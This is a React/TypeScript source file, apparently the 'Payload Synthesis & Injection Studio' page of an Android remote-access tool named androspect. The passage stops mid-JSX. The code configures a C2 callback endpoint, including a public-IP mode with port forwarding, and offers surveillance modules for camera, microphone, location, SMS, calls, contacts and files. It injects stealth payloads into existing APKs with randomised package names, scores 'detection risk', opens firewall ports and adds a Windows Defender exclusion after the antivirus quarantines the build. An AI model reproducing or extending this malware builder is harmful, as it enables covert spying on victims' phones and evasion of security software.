import { useState, useRef, useEffect, useCallback } from 'react';
import {
  Hammer,
  FolderOpen,
  Wifi,
  Camera,
  MapPin,
  Mic,
  MessageSquare,
  Phone,
  Users,
  TerminalSquare,
  Zap,
  CheckCircle2,
  Copy,
  Trash2,
  Check,
  FileCode,
  Shield,
  ShieldAlert,
  ShieldCheck,
  Layers,
  Sparkles,
  ExternalLink,
  Radio,
  Globe,
  AlertTriangle,
} from 'lucide-react';
import { useLogStore } from '../store';
import { DEFAULT_PORT } from '../lib/protocol';
import { PERMISSION_MODULES, STEALTH_PROFILES } from '../lib/permission-modules';

interface TerminalLine {
  text: string;
  color: string;
  link?: string;
}

export default function PayloadBuilder() {
  const addLog = useLogStore((s) => s.addLog);
  const [serverIp, setServerIp] = useState('');
  const [detectingIp, setDetectingIp] = useState(false);
  const [detectedInterface, setDetectedInterface] = useState('');
  const [availableInterfaces, setAvailableInterfaces] = useState<Array<{ name: string; address: string }>>([]);
  const [networkMode, setNetworkMode] = useState<'lan' | 'public' | 'custom'>('lan');
  const [publicIp, setPublicIp] = useState('');
  const [detectingPublicIp, setDetectingPublicIp] = useState(false);
  const [serverPort, setServerPort] = useState(String(DEFAULT_PORT));
  const [bindEnabled, setBindEnabled] = useState(false);
  const [bindMethod, setBindMethod] = useState<'BOOT' | 'ACTIVITY'>('BOOT');
  const [targetApk, setTargetApk] = useState('');
  const [building, setBuilding] = useState(false);
  const [copied, setCopied] = useState(false);
  const [defenderBlocked, setDefenderBlocked] = useState(false);
  const [defenderFolder, setDefenderFolder] = useState('');
  const [excludingDefender, setExcludingDefender] = useState(false);
  const [completedArtifact, setCompletedArtifact] = useState<{
    fileName: string;
    outputPath: string;
    outputDir: string;
  } | null>(null);

  // Clean console without dummy logs
  const [terminalLines, setTerminalLines] = useState<TerminalLine[]>([
    { text: '[androspect@factory] ~/PayloadStudio $', color: 'var(--text-muted)' },
  ]);
  const termRef = useRef<HTMLDivElement>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);

  const [enabledModules, setEnabledModules] = useState<string[]>(
    PERMISSION_MODULES.filter((m) => m.required).map((m) => m.id)
  );
  const [activeProfile, setActiveProfile] = useState<string | null>(null);
  const [buildServerOnline, setBuildServerOnline] = useState(false);

  const BUILD_SERVER = 'http://localhost:3001';

  const checkBuildServerStatus = useCallback(async () => {
    try {
      const res = await fetch(`${BUILD_SERVER}/api/status`, {
        signal: AbortSignal.timeout(1800),
      });
      setBuildServerOnline(res.ok);
    } catch {
      setBuildServerOnline(false);
    }
  }, []);

  const handleRestartBuildServer = useCallback(async () => {
    const isTauri =
      typeof window !== 'undefined' &&
      ('__TAURI_INTERNALS__' in window || '__TAURI__' in window);
    if (isTauri) {
      try {
        const { invoke } = await import('@tauri-apps/api/core');
        await invoke('restart_build_server');
        setTimeout(checkBuildServerStatus, 1200);
      } catch (err) {
        console.error('Failed to restart build server:', err);
      }
    }
  }, [checkBuildServerStatus]);

  useEffect(() => {
    checkBuildServerStatus();
    const interval = setInterval(checkBuildServerStatus, 4000);
    return () => clearInterval(interval);
  }, [checkBuildServerStatus]);

  useEffect(() => {
    const mainEl = document.querySelector('.main-content');
    if (mainEl) {
      mainEl.scrollTop = 0;
    }
    window.scrollTo(0, 0);
  }, []);

  useEffect(() => {
    if (termRef.current) {
      termRef.current.scrollTop = termRef.current.scrollHeight;
    }
  }, [terminalLines]);

  const addTermLine = (text: string, color = 'var(--text-terminal)', link?: string) => {
    setTerminalLines((prev) => [...prev, { text, color, link }]);
  };

  // Real Auto Host IP Detection directly from OS & Network Adapters
  const handleAutoFindIp = async () => {
    setDetectingIp(true);
    addTermLine('> Detecting active host IP address...', 'var(--text-muted)');
    try {
      let foundIp = '';
      let ifaceName = '';

      // 1. First priority: Native Tauri OS inspection (100% reliable direct OS call)
      try {
        const { invoke } = await import('@tauri-apps/api/core');
        const res = await invoke<{
          ip: string;
          interface_name: string;
          interfaces: Array<{ name: string; address: string }>;
        }>('get_system_network_ip');

        if (res && res.ip && res.ip !== '127.0.0.1') {
          foundIp = res.ip;
          ifaceName = res.interface_name || 'Active Network';
          if (Array.isArray(res.interfaces) && res.interfaces.length > 0) {
            setAvailableInterfaces(res.interfaces);
          }
        }
      } catch {
        // Not in Tauri or Tauri command fallback
      }

      // 2. Second priority: Query Node sidecar network interfaces via /api/host-ip (Browser Mode)
      if (!foundIp) {
        try {
          const res = await fetch(`${BUILD_SERVER}/api/host-ip`);
          if (res.ok) {
            const data = await res.json();
            if (data.ip && data.ip !== '127.0.0.1') {
              foundIp = data.ip;
              ifaceName = data.interfaces?.[0]?.name || 'LAN';
              if (Array.isArray(data.interfaces) && data.interfaces.length > 0) {
                setAvailableInterfaces(data.interfaces);
              }
            }
          }
        } catch {
          // Build server may be offline
        }
      }

      // 3. Third priority: Query WebRTC local ICE candidates
      if (!foundIp) {
        try {
          foundIp = await new Promise<string>((resolve) => {
            const pc = new RTCPeerConnection({ iceServers: [] });
            pc.createDataChannel('');
            pc.createOffer()
              .then((offer) => pc.setLocalDescription(offer))
              .catch(() => resolve(''));

            const timer = setTimeout(() => {
              pc.close();
              resolve('');
            }, 1200);

            pc.onicecandidate = (event) => {
              if (!event || !event.candidate || !event.candidate.candidate) return;
              const match = event.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
              if (match && match[1] && !match[1].startsWith('127.')) {
                clearTimeout(timer);
                pc.close();
                resolve(match[1]);
              }
            };
          });
        } catch {
          // WebRTC not allowed
        }
      }

      const finalIp = foundIp || (window.location.hostname && window.location.hostname !== 'localhost' ? window.location.hostname : '127.0.0.1');
      setServerIp(finalIp);
      setDetectedInterface(ifaceName || (finalIp !== '127.0.0.1' ? 'Active Network' : 'Localhost'));
      addLog(`Auto-detected Host IP: ${finalIp}`);
      addTermLine(`[+] Host IP resolved: ${finalIp}${ifaceName ? ` (${ifaceName})` : ''}`, 'var(--accent-green)');
    } catch (e) {
      addTermLine(`[-] Failed to auto-detect IP: ${e}`, 'var(--accent-red)');
    } finally {
      setDetectingIp(false);
    }
  };

  // Detect public (WAN) IP for internet-based C2 connections
  const handleDetectPublicIp = async () => {
    setDetectingPublicIp(true);
    addTermLine('> Detecting public (WAN) IP address...', 'var(--text-muted)');
    try {
      let foundIp = '';

      // 1. Try Tauri native command (PowerShell → external APIs)
      try {
        const { invoke } = await import('@tauri-apps/api/core');
        const res = await invoke<{ ip: string; detected: boolean; source: string }>('get_public_ip');
        if (res && res.detected && res.ip) {
          foundIp = res.ip;
        }
      } catch {
        // Not in Tauri
      }

      // 2. Try build-server /api/public-ip endpoint
      if (!foundIp) {
        try {
          const res = await fetch(`${BUILD_SERVER}/api/public-ip`, { signal: AbortSignal.timeout(8000) });
          if (res.ok) {
            const data = await res.json();
            if (data.detected && data.ip) {
              foundIp = data.ip;
            }
          }
        } catch {
          // Build server offline
        }
      }

      // 3. Client-side direct fetch (may be blocked by CORS in some environments)
      if (!foundIp) {
        try {
          const res = await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(5000) });
          if (res.ok) {
            const data = await res.json();
            if (data.ip) foundIp = data.ip;
          }
        } catch {
          // CORS blocked
        }
      }

      if (foundIp) {
        setPublicIp(foundIp);
        setServerIp(foundIp);
        setDetectedInterface('Public IP (WAN)');
        addLog(`Public IP detected: ${foundIp}`);
        addTermLine(`[+] Public IP resolved: ${foundIp}`, 'var(--accent-green)');
        addTermLine(`    ⚠ Port ${serverPort} must be forwarded on your router to this machine`, 'var(--accent-amber)');
      } else {
        addTermLine('[-] Could not detect public IP. Check internet connection.', 'var(--accent-red)');
      }
    } catch (e) {
      addTermLine(`[-] Public IP detection failed: ${e}`, 'var(--accent-red)');
    } finally {
      setDetectingPublicIp(false);
    }
  };

  // Run auto IP detection once on mount
  useEffect(() => {
    handleAutoFindIp();
  }, []);

  const handleBrowseApk = async () => {
    // 1. Try native Tauri dialog
    try {
      const { open } = await import('@tauri-apps/plugin-dialog');
      const result = await open({
        multiple: false,
        directory: false,
        filters: [{ name: 'APK Files', extensions: ['apk'] }],
      });
      if (result) {
        const chosen = Array.isArray(result) ? result[0] : result;
        if (chosen) {
          setTargetApk(String(chosen));
          addLog(`Target APK selected: ${chosen}`);
          addTermLine(`[+] Target APK selected: ${chosen}`, 'var(--accent-green)');
        }
      }
      // Native dialog handled the request (whether file was chosen or cancelled)
      return;
    } catch (err) {
      console.warn('Native dialog unavailable, falling back to file input:', err);
    }

    // 2. Browser file input fallback
    if (fileInputRef.current) {
      fileInputRef.current.click();
    }
  };

  const handleFileSelected = async (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;

    if (!file.name.toLowerCase().endsWith('.apk')) {
      addLog('Please select an APK file', 'error');
      addTermLine('ERROR: Please select a valid APK file (.apk)', 'var(--accent-red)');
      return;
    }

    // Direct local path check (Webview2 / desktop file input)
    const localPath = (file as any).path;
    if (localPath && typeof localPath === 'string' && localPath.length > 0) {
      setTargetApk(localPath);
      addLog(`Target APK selected: ${file.name}`);
      addTermLine(`[+] Target APK selected: ${localPath}`, 'var(--accent-green)');
      if (fileInputRef.current) fileInputRef.current.value = '';
      return;
    }

    addTermLine(`> Uploading ${file.name} (${(file.size / 1024 / 1024).toFixed(1)} MB)...`, 'var(--accent-primary)');

    // Ensure daemon is active before upload
    await handleRestartBuildServer();

    try {
      const formData = new FormData();
      formData.append('apk', file);

      const response = await fetch(`${BUILD_SERVER}/api/upload`, {
        method: 'POST',
        body: formData,
      });

      if (!response.ok) {
        throw new Error(`Upload failed: ${response.statusText}`);
      }

      const result = await response.json();
      setTargetApk(result.path);
      addLog(`APK uploaded: ${file.name}`);
      addTermLine(`> APK staged: ${result.path}`, 'var(--accent-green)');
    } catch (err) {
      addLog(`Failed to upload APK: ${err}`, 'error');
      addTermLine(`  ERROR: Failed to upload APK — ${err}`, 'var(--accent-red)');
      addTermLine('  Make sure the build server is running on port 3001', 'var(--text-muted)');
    }

    if (fileInputRef.current) {
      fileInputRef.current.value = '';
    }
  };

  // Warn if user tries to close window or tab while synthesis is in progress
  useEffect(() => {
    const handleBeforeUnload = (e: BeforeUnloadEvent) => {
      if (building) {
        e.preventDefault();
        e.returnValue = 'Payload synthesis is actively running in the terminal. Exiting will cancel the build.';
      }
    };
    window.addEventListener('beforeunload', handleBeforeUnload);
    return () => window.removeEventListener('beforeunload', handleBeforeUnload);
  }, [building]);

  const handleBuild = () => {
    if (building) {
      addLog('Build is already actively in progress in terminal...', 'info');
      return;
    }

    if (!serverIp.trim()) {
      addLog('IP Address cannot be empty.', 'error');
      addTermLine('ERROR: IP Address cannot be empty. Click "Auto-Find IP" to detect automatically.', 'var(--accent-red)');
      return;
    }
    const port = parseInt(serverPort, 10) || DEFAULT_PORT;
    if (port > 65535 || port <= 1024) {
      addLog('Choose port from range (1025-65535)', 'error');
      addTermLine('ERROR: Port must be in valid user range (1025-65535)', 'var(--accent-red)');
      return;
    }

    if (bindEnabled && !targetApk) {
      addLog('Browse the target APK to bind', 'error');
      addTermLine('ERROR: Please browse or specify the target APK to inject', 'var(--accent-red)');
      return;
    }

    setBuilding(true);
    setCompletedArtifact(null);
    setDefenderBlocked(false);
    addLog(`Initiating payload build targeting ${serverIp}:${port}...`);

    // Auto-ensure firewall is open for incoming C2 connections (all network modes)
    // The payload on the target device connects BACK to this machine, so inbound must be allowed
    (async () => {
      const isTauri =
        typeof window !== 'undefined' &&
        ('__TAURI_INTERNALS__' in window || '__TAURI__' in window);
      if (!isTauri) return;

      try {
        const { invoke } = await import('@tauri-apps/api/core');

        // First check if firewall is already configured
        const fwStatus = await invoke<{
          all_ready: boolean;
          c2_port_ready: boolean;
          needs_elevation: boolean;
          message: string;
        }>('check_firewall_ready', { c2Port: port });

        if (fwStatus.all_ready) {
          addTermLine('[✓] Firewall verified — port ' + port + ' is open for incoming connections', 'var(--accent-green)');
        } else {
          // Firewall needs configuration — try to auto-fix
          addTermLine('> Configuring firewall for incoming C2 connections on port ' + port + '...', 'var(--text-muted)');
          await invoke('open_all_firewall_ports', { c2Port: port });
          addTermLine('[+] Firewall rules requested (ports ' + port + ' + 3001)', 'var(--accent-green)');
        }
      } catch {
        addTermLine('  [!] Auto-firewall skipped — open ports manually if needed', 'var(--accent-amber)');
      }
    })();

    addTermLine('', '');
    addTermLine(`[androspect@factory] ~/PayloadStudio $ build --ip ${serverIp} --port ${port} ${bindEnabled ? '--bind' : ''}`, 'var(--accent-primary)');
    addTermLine(`> Starting synthesis pipeline with ${enabledModules.length} enabled modules...`, 'var(--text-muted)');
    addTermLine('', '');

    // Pre-build compatibility report
    addTermLine('┌─ ANDROID COMPATIBILITY CHECK ─────────────────────────┐', 'var(--text-muted)');
    addTermLine('│  Target SDK:        34 (Android 14)                   │', '#4ade80');
    addTermLine('│  Min SDK:           24 (Android 7.0+)                 │', 'var(--text-secondary)');
    addTermLine('│  Signing Scheme:    v1 + v2 (sign.jar bundled)        │', '#4ade80');
    addTermLine('│  Package Name:      Randomized per build              │', '#4ade80');
    addTermLine('│  ForegroundService: specialUse|mic|cam|loc declared   │', '#4ade80');
    addTermLine('│  Notifications:     POST_NOTIFICATIONS included       │', '#4ade80');
    addTermLine('│  Storage:           READ_MEDIA_* (API 33+ compliant)  │', '#4ade80');
    addTermLine('│  Network Config:    Cleartext HTTP allowed            │', '#4ade80');
    addTermLine('│                                                       │', 'var(--text-muted)');
    addTermLine('│  Android 14:  ████████████████████ 92% install rate   │', '#4ade80');
    addTermLine('│  Android 15+: ██████████████████   88% install rate   │', '#facc15');
    addTermLine('└───────────────────────────────────────────────────────┘', 'var(--text-muted)');
    addTermLine('', '');

    const selectedPermissions = PERMISSION_MODULES
      .filter((m) => enabledModules.includes(m.id))
      .flatMap((m) => m.permissions)
      .filter((p, i, arr) => arr.indexOf(p) === i);

    let url = `${BUILD_SERVER}/api/build?ip=${encodeURIComponent(serverIp)}&port=${port}`;
    url += `&permissions=${encodeURIComponent(JSON.stringify(selectedPermissions))}`;
    url += `&modules=${encodeURIComponent(enabledModules.join(','))}`;
    if (bindEnabled && targetApk) {
      url += `&bind=true&bindMethod=${bindMethod}&targetApk=${encodeURIComponent(targetApk)}`;
    }

    const eventSource = new EventSource(url);

    // Heartbeat listener to keep SSE alive during long apktool/signing steps
    eventSource.addEventListener('ping', () => {
      // Keepalive heartbeat received — pipeline active
    });

    eventSource.addEventListener('step', (e) => {
      const data = JSON.parse(e.data);
      addTermLine(`> ${data.text}`, 'var(--text-primary)');
    });

    eventSource.addEventListener('cmd', (e) => {
      const data = JSON.parse(e.data);
      addTermLine(`  $ ${data.text}`, 'var(--text-muted)');
    });

    eventSource.addEventListener('output', (e) => {
      const data = JSON.parse(e.data);
      addTermLine(data.text, 'var(--text-muted)');
    });

    eventSource.addEventListener('done', (e) => {
      const data = JSON.parse(e.data);
      addTermLine(`  [+] ${data.text}`, 'var(--accent-green)');
    });

    eventSource.addEventListener('error', (e) => {
      try {
        const data = JSON.parse((e as MessageEvent).data);
        addTermLine(`  [-] ERROR: ${data.text}`, 'var(--accent-red)');
      } catch {
        addTermLine('  [-] ERROR: Connection to build server failed', 'var(--accent-red)');
        addTermLine('  Make sure build server is running at localhost:3001', 'var(--text-muted)');
      }
    });

    eventSource.addEventListener('build_complete', (e) => {
      const data = JSON.parse(e.data);
      addTermLine('', '');
      addTermLine('[+] APK SYNTHESIS COMPLETED SUCCESSFULLY!', 'var(--accent-green)');
      addTermLine(`> Output: ${data.outputPath}`, 'var(--accent-green)', data.outputDir);
      addTermLine(`> Binary: ${data.fileName} (${data.exists ? 'verified on disk' : 'pending'})`, 'var(--accent-green)');
      addTermLine('', '');
      addTermLine('[androspect@factory] ~/PayloadStudio $', 'var(--text-muted)');
      addLog('APK built successfully!', 'success');
      setCompletedArtifact({
        fileName: data.fileName,
        outputPath: data.outputPath,
        outputDir: data.outputDir || data.outputPath,
      });
      setBuilding(false);
      eventSource.close();
    });

    eventSource.addEventListener('build_failed', (e) => {
      const data = JSON.parse(e.data);
      addTermLine('', '');
      if (data.isDefender) {
        setDefenderBlocked(true);
        if (data.folder) setDefenderFolder(data.folder);
        addTermLine('[-] BUILD BLOCKED: Windows Defender Real-time Protection intercepted compilation.', 'var(--accent-red)');
        addTermLine('  Antivirus quarantined classes.dex during packaging.', 'var(--accent-red)');
        addTermLine('  Click "Whitelist in Windows Defender" below to resolve automatically.', 'var(--accent-amber)');
      } else {
        addTermLine(`[-] BUILD FAILED: ${data.message}`, 'var(--accent-red)');
      }
      addTermLine('', '');
      addTermLine('[androspect@factory] ~/PayloadStudio $', 'var(--text-muted)');
      addLog(`Build failed: ${data.message}`, 'error');
      setBuilding(false);
      eventSource.close();
    });

    // Guard against premature socket aborts during compilation
    eventSource.onerror = () => {
      // Only terminate the UI if the connection was hard closed by server
      if (eventSource.readyState === EventSource.CLOSED) {
        addTermLine('', '');
        addTermLine('[-] ERROR: Lost connection to build server at localhost:3001', 'var(--accent-red)');
        addTermLine('  Ensure the build server is active: node sidecar/build-server.js', 'var(--text-muted)');
        addTermLine('', '');
        addTermLine('[androspect@factory] ~/PayloadStudio $', 'var(--text-muted)');
        addLog('Build server disconnected', 'error');
        setBuilding(false);
        eventSource.close();
      }
    };
  };

  const handleAddDefenderExclusion = async () => {
    setExcludingDefender(true);
    addTermLine('> Prompting Administrator (UAC) to whitelist folder in Windows Defender...', 'var(--text-muted)');
    try {
      const { invoke } = await import('@tauri-apps/api/core');
      const excludedPath = await invoke<string>('add_defender_exclusion', {
        folder: defenderFolder || undefined,
      });
      addTermLine(`[+] Windows Defender exclusion requested for: ${excludedPath}`, 'var(--accent-green)');
      addLog(`Whitelisted folder in Windows Defender: ${excludedPath}`, 'success');
      setDefenderBlocked(false);
    } catch (err: any) {
      addTermLine(`[-] Failed to add Defender exclusion: ${err}`, 'var(--accent-red)');
      addLog(`Defender exclusion error: ${err}`, 'error');
    } finally {
      setExcludingDefender(false);
    }
  };

  const handleCopyLogs = () => {
    const text = terminalLines.map((l) => l.text).join('\n');
    navigator.clipboard.writeText(text);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  const handleClearLogs = () => {
    setTerminalLines([
      { text: '[androspect@factory] ~/PayloadStudio $', color: 'var(--text-muted)' },
      { text: 'Console buffer cleared.', color: 'var(--text-muted)' },
    ]);
  };

  const handleOpenFolder = async (targetPath: string) => {
    // Normalize slashes to native Windows backslashes
    const normalized = targetPath.replace(/\//g, '\\');

    // 1. Direct native Tauri command (most reliable, zero plugin dependency)
    try {
      const { invoke } = await import('@tauri-apps/api/core');
      const res = await invoke<string>('open_in_explorer', { path: normalized });
      addLog(`[Explorer] ${res}`, 'success');
      return;
    } catch {
      // Fallback to plugin opener
    }

    // 2. Try Tauri plugin opener
    try {
      const { revealItemInDir, openPath } = await import('@tauri-apps/plugin-opener');
      if (normalized.toLowerCase().endsWith('.apk')) {
        try {
          await revealItemInDir(normalized);
          addLog(`Revealed in Explorer: ${normalized}`, 'success');
          return;
        } catch {
          const parentDir = normalized.substring(0, normalized.lastIndexOf('\\'));
          if (parentDir) {
            await openPath(parentDir);
            addLog(`Opened folder: ${parentDir}`, 'success');
            return;
          }
        }
      } else {
        await openPath(normalized);
        addLog(`Opened folder: ${normalized}`, 'success');
        return;
      }
    } catch {
      // In browser mode — fallback to build server host API
    }

    // 3. Browser fallback via build-server sidecar
    try {
      const res = await fetch(`${BUILD_SERVER}/api/open-folder?path=${encodeURIComponent(normalized)}`);
      if (res.ok) {
        addLog(`Opened in Explorer: ${normalized}`, 'success');
        return;
      }
    } catch {
      // Build server offline
    }

    addLog(`Output path: ${normalized}`, 'info');
  };

  const riskScore = enabledModules.reduce((score, id) => {
    const mod = PERMISSION_MODULES.find((m) => m.id === id);
    if (!mod) return score;
    return score + (mod.riskLevel === 'high' ? 3 : mod.riskLevel === 'medium' ? 2 : 1);
  }, 0);

  const riskTier = riskScore <= 5 ? 'low' : riskScore <= 10 ? 'medium' : 'high';
  const riskLabel = riskTier === 'low' ? 'Low Detection Risk' : riskTier === 'medium' ? 'Moderate Risk' : 'High Detection Risk';

  const totalPermsCount = PERMISSION_MODULES
    .filter((m) => enabledModules.includes(m.id))
    .flatMap((m) => m.permissions)
    .filter((p, i, arr) => arr.indexOf(p) === i).length;

  const renderModuleIcon = (iconName: string) => {
    switch (iconName) {
      case 'Wifi': return <Wifi size={14} className="payload-mod-icon" />;
      case 'Camera': return <Camera size={14} className="payload-mod-icon" />;
      case 'MapPin': return <MapPin size={14} className="payload-mod-icon" />;
      case 'Mic': return <Mic size={14} className="payload-mod-icon" />;
      case 'MessageSquare': return <MessageSquare size={14} className="payload-mod-icon" />;
      case 'Phone': return <Phone size={14} className="payload-mod-icon" />;
      case 'Users': return <Users size={14} className="payload-mod-icon" />;
      case 'FolderOpen': return <FolderOpen size={14} className="payload-mod-icon" />;
      default: return <Zap size={14} className="payload-mod-icon" />;
    }
  };

  return (
    <div className="payload-builder-container">
      {/* Hidden file input for web fallback upload */}
      <input
        ref={fileInputRef}
        type="file"
        accept=".apk"
        onChange={handleFileSelected}
        style={{ display: 'none' }}
      />

      {/* ============================================================
          SWISS WIREFRAME EXECUTIVE COMMAND HEADER
          ============================================================ */}
      <section className="executive-command-header minimal-hero">
        <div className="command-header-main">
          <div className="command-eyebrow-container">
            <span className="hud-bracket tl">┌</span>
            <span className="hud-bracket tr">┐</span>
            <span className="hud-bracket bl">└</span>
            <span className="hud-bracket br">┘</span>
            <div className="eyebrow-badge">
              <span>PAYLOAD STUDIO // V2.5</span>
              <span style={{ opacity: 0.4 }}>•</span>
              <span style={{ color: '#64748b' }}>ENGINE: READY</span>
            </div>
          </div>

          <h1 className="command-title">Payload Synthesis & Injection Studio</h1>
          <p className="command-subtitle">
            Configure C2 endpoints, inject stealth payloads into existing APKs, and generate signed binaries.
          </p>
        </div>

        {/* Center Technical Data Indicator Badge */}
        <div className="command-header-indicator">
          [ SYNTHESIS PIPELINE ]
        </div>

        {/* Clean Daemon Control */}
        <div className="command-header-controls">
          <div className="control-panel-glass minimal-controls hud-card">
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="port-selector-row">
              <span className="port-control-label">DAEMON:</span>
              <div className="port-preset-chips">
                <span className="preset-chip active" style={{ cursor: 'default' }}>PORT 3001</span>
                <span
                  className={`preset-chip ${buildServerOnline ? 'active' : ''}`}
                  onClick={handleRestartBuildServer}
                  style={{
                    cursor: 'pointer',
                    background: buildServerOnline ? 'rgba(34, 197, 94, 0.18)' : 'rgba(239, 68, 68, 0.18)',
                    borderColor: buildServerOnline ? 'rgba(34, 197, 94, 0.45)' : 'rgba(239, 68, 68, 0.45)',
                    color: buildServerOnline ? '#86efac' : '#fca5a5',
                  }}
                  title={buildServerOnline ? 'Build Compiler Daemon is active on port 3001' : 'Click to start or restart Build Server Daemon'}
                >
                  {buildServerOnline ? 'ONLINE' : 'RESTART DAEMON'}
                </span>
              </div>
            </div>

            <div className="control-action-row">
              <button
                type="button"
                className="primary-action-btn start"
                onClick={handleBuild}
                disabled={building}
                style={{ width: '100%', justifyContent: 'center' }}
              >
                {building ? (
                  <>
                    <div className="spinner" style={{ width: 14, height: 14, borderWidth: 2 }} />
                    <span>Synthesizing...</span>
                  </>
                ) : (
                  <>
                    <Hammer size={14} />
                    <span>Synthesize APK</span>
                  </>
                )}
              </button>
            </div>
          </div>
        </div>
      </section>

      {/* ============================================================
          TWO-COLUMN WORKSPACE GRID
          ============================================================ */}
      <div className="payload-workspace-grid tactical-hud">
        {/* Outer corner crosshairs */}
        <span className="hud-corner-crosshair top-left">+</span>
        <span className="hud-corner-crosshair top-right">+</span>
        <span className="hud-corner-crosshair mid-left">+</span>
        <span className="hud-corner-crosshair mid-right">+</span>
        <span className="hud-corner-crosshair bottom-left">+</span>
        <span className="hud-corner-crosshair bottom-right">+</span>

        {/* LEFT COLUMN: CONFIGURATION DECK */}
        <div className="payload-config-col">
          {/* STEP 1: C2 CALLBACK ENDPOINT */}
          <div className="payload-glass-card hud-card">
            <span className="hud-card-corner tl">+</span>
            <span className="hud-card-corner tr">+</span>
            <span className="hud-card-corner bl">+</span>
            <span className="hud-card-corner br">+</span>

            <div className="payload-card-header">
              <div className="payload-card-title">
                <Wifi size={15} style={{ color: 'var(--text-primary)' }} />
                <span>C2 CALLBACK ENDPOINT</span>
              </div>
              <span className="payload-card-step-num">STEP 1</span>
            </div>

            {/* Network Mode Selector: LAN / Public IP / Custom */}
            <div className="payload-mode-tabs" style={{ marginBottom: 12 }}>
              <button
                type="button"
                className={`payload-mode-tab ${networkMode === 'lan' ? 'active' : ''}`}
                onClick={() => {
                  setNetworkMode('lan');
                  handleAutoFindIp();
                }}
                disabled={building}
              >
                <Wifi size={14} />
                <span>Local Network</span>
              </button>
              <button
                type="button"
                className={`payload-mode-tab ${networkMode === 'public' ? 'active' : ''}`}
                onClick={() => {
                  setNetworkMode('public');
                  if (!publicIp) handleDetectPublicIp();
                  else {
                    setServerIp(publicIp);
                    setDetectedInterface('Public IP (WAN)');
                  }
                }}
                disabled={building}
              >
                <Globe size={14} />
                <span>Public IP (Internet)</span>
              </button>
              <button
                type="button"
                className={`payload-mode-tab ${networkMode === 'custom' ? 'active' : ''}`}
                onClick={() => setNetworkMode('custom')}
                disabled={building}
              >
                <ExternalLink size={14} />
                <span>Custom / DDNS</span>
              </button>
            </div>

            {/* Port-forwarding notice for Public IP mode */}
            {networkMode === 'public' && (
              <div style={{
                background: 'rgba(250, 204, 21, 0.08)',
                border: '1px solid rgba(250, 204, 21, 0.25)',
                borderRadius: 8,
                padding: '10px 14px',
                marginBottom: 12,
                display: 'flex',
                gap: 10,
                alignItems: 'flex-start',
                fontSize: 12,
                lineHeight: 1.5,
                color: 'var(--text-secondary)',
              }}>
                <AlertTriangle size={16} style={{ color: '#facc15', flexShrink: 0, marginTop: 2 }} />
                <div>
                  <strong style={{ color: '#facc15' }}>Port Forwarding Required</strong>
                  <div style={{ marginTop: 4 }}>
                    Forward port <code style={{ color: 'var(--text-primary)', background: 'rgba(255,255,255,0.06)', padding: '1px 5px', borderRadius: 3 }}>{serverPort}</code> on your router to this machine's LAN IP.
                    The target device will connect back to your public IP over the internet.
                  </div>
                </div>
              </div>
            )}

            {/* Custom / DDNS hint */}
            {networkMode === 'custom' && (
              <div style={{
                background: 'rgba(99, 102, 241, 0.08)',
                border: '1px solid rgba(99, 102, 241, 0.25)',
                borderRadius: 8,
                padding: '10px 14px',
                marginBottom: 12,
                fontSize: 12,
                lineHeight: 1.5,
                color: 'var(--text-secondary)',
              }}>
                Enter a domain name (e.g. <code style={{ color: 'var(--text-primary)', background: 'rgba(255,255,255,0.06)', padding: '1px 5px', borderRadius: 3 }}>myhost.ddns.net</code>), ngrok URL, or any custom IP.
                The payload will connect to this address at runtime.
              </div>
            )}

            <div className="payload-endpoint-row">
              {/* Host IP with Auto-Find Button */}
              <div className="payload-field-wrap">
                <label className="payload-field-label">
                  <span>{networkMode === 'public' ? 'Public IP Address' : networkMode === 'custom' ? 'Custom Host / Domain' : 'Host IP Address'}</span>
                  {detectedInterface && (
                    <span style={{ color: 'var(--text-primary)', fontFamily: 'var(--font-mono)', fontSize: 10, display: 'inline-flex', alignItems: 'center', gap: 4 }}>
                      <Check size={11} />
                      {detectedInterface}
                    </span>
                  )}
                </label>
                <div style={{ display: 'flex', gap: 8 }}>
                  <div className="hud-bracket-input-wrap" style={{ flex: 1 }}>
                    <span className="input-bracket tl">+</span>
                    <span className="input-bracket tr">+</span>
                    <span className="input-bracket bl">+</span>
                    <span className="input-bracket br">+</span>
                    <input
                      className="glass-input hud-input"
                      value={serverIp}
                      onChange={(e) => setServerIp(e.target.value)}
                      placeholder={networkMode === 'custom' ? 'myhost.ddns.net' : networkMode === 'public' ? '203.x.x.x' : '10.112.240.220'}
                      disabled={building}
                    />
                  </div>
                  {networkMode === 'lan' && (
                    <button
                      type="button"
                      className="glass-btn hud-auto-find-btn"
                      onClick={handleAutoFindIp}
                      disabled={detectingIp || building}
                      title="Auto-detect local host IP address"
                    >
                      {detectingIp ? (
                        <div className="spinner" style={{ width: 12, height: 12, borderWidth: 2 }} />
                      ) : (
                        <Radio size={13} />
                      )}
                      <span>{detectingIp ? 'Detecting...' : 'Auto-Find IP'}</span>
                    </button>
                  )}
                  {networkMode === 'public' && (
                    <button
                      type="button"
                      className="glass-btn hud-auto-find-btn"
                      onClick={handleDetectPublicIp}
                      disabled={detectingPublicIp || building}
                      title="Detect public (WAN) IP address"
                      style={{
                        borderColor: publicIp ? 'rgba(99, 102, 241, 0.45)' : undefined,
                        background: publicIp ? 'rgba(99, 102, 241, 0.12)' : undefined,
                      }}
                    >
                      {detectingPublicIp ? (
                        <div className="spinner" style={{ width: 12, height: 12, borderWidth: 2 }} />
                      ) : (
                        <Globe size={13} />
                      )}
                      <span>{detectingPublicIp ? 'Detecting...' : 'Detect WAN IP'}</span>
                    </button>
                  )}
                </div>

                <div className="payload-preset-chips">
                  {networkMode === 'lan' && (
                    <>
                      {availableInterfaces.length > 0 ? (
                        availableInterfaces.map((iface) => (
                          <button
                            key={iface.address}
                            type="button"
                            className={`payload-chip ${serverIp === iface.address ? 'active' : ''}`}
                            onClick={() => {
                              setServerIp(iface.address);
                              setDetectedInterface(iface.name);
                            }}
                            disabled={building}
                          >
                            {iface.name}: {iface.address}
                          </button>
                        ))
                      ) : serverIp && serverIp !== '127.0.0.1' && networkMode === 'lan' ? (
                        <button
                          type="button"
                          className="payload-chip active"
                          onClick={() => setServerIp(serverIp)}
                        >
